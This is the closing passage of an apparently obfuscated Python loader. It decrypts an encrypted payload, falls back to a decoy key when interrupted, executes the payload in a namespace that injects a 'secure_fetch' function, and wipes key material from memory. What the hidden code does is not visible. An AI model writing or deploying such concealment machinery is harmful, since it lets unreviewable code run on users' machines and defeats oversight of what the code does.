  if _DEBUG: print(_cryptonaut43('617a67e565e774eda8121e681586d524716e6aeb769315f5c342303837baf30f535042824aa840a1a7582f2722ee72e7ae1e76f679957b'))
  _obj=_ghostmode37(_root_id)
  if _DEBUG: print(_cryptonaut43('617a67e565e774eda8121e681586d524716e6aeb769315f5d4472c3c76aaf9144a5f51c150e7cd55130b0c037aeee00643524ac35ce75cbce65b632c3fabfb145f5550d151'))
 except SystemExit:
  if _DEBUG: print(_cryptonaut43('617a67e565e77cb9e85f632925a2f9475d5f42c354eb0fb1ee4a2e6532a7f10a1a5c40d059ab46bda740266832abf30843100b8c'))
  _dk=_hm.new(bytes(_bk),b"decoy_fixed_key",_hl.sha256).digest()
  _nggaktembus16=bytearray(_dk)
  _obj=_ghostmode37(_decoy_id)
 del _root_id,_decoy_id;_gc.collect()
 _ns={"__name__":"__main__","__file__":__file__,"__builtins__":_bi,"__spec__":None,"secure_fetch":_ngapainbro76}
 if _DEBUG: print(_cryptonaut43('617a67e565e774eca8121e681586d524716e6aeb769315f5c253262b23baf9095d1e55c341ab40b4e30ba1c8c2eefa0e515f05c14aa65cbda758263c33a2f10f1a574bcb18fa0fa6e24c252923a2e4475e5705d259be43bae64f'))
 _santuyy16(_obj,_ns)
 _siapasih60(_ns)
 _zdecode58()
try:
 _cobaajadulu90(_cipherwall93,_nggaktembus16)
 _shadowexec63(_cipherwall93)
 _shadowexec63(_nggaktembus16)
 try:
  import ctypes as _cw3
  if isinstance(_cipherwall93, bytearray) and len(_cipherwall93) > 0:
   _cw3.memset((_cw3.c_char*len(_cipherwall93)).from_buffer(_cipherwall93),0,len(_cipherwall93))
  if isinstance(_nggaktembus16, bytearray) and len(_nggaktembus16) > 0:
   _cw3.memset((_cw3.c_char*len(_nggaktembus16)).from_buffer(_nggaktembus16),0,len(_nggaktembus16))
 except:pass
 del _cipherwall93,_nggaktembus16;_gc.collect()
except SystemExit as _e:_sys.exit(_e.code)
except Exception as _e:
 if _os.environ.get("OBF_DEBUG","0")=="1":
  import traceback
  print("="*55)
  print(_cryptonaut43('617a67e565e76a8dc46e131c1f81de476e7b77f67989689ec67b79'))
  print(f"  Type : {type(_e).__name__}")
  print(f"  Value: {_e}")
  traceback.print_exc()
  print("="*55)
  print(_cryptonaut43('617a67e565e765bcec4a632b24afe30f1a6d60e07d8b7a98a7707a676f93b05a1a5344d159ab4ebda75b312722abfb14531149cd59a34aa7'))
  print(_cryptonaut43('617a67e565e765bcec4a632b24afe30f1a6d60f16d836e9da7707a676f93b05a1a5344d159ab4ebda74f2a6826afe90b555f418d4ba45dbcf75f632925a2f9'))
  print(_cryptonaut43('617a67e565e77abbf35e286825abf7015b4b49d602e75fb4f45f2a2337a0b013535a44c918a64bb4a75f2c273aeef909505b4ed151e74ebef34225'))
 _sys.exit(9)
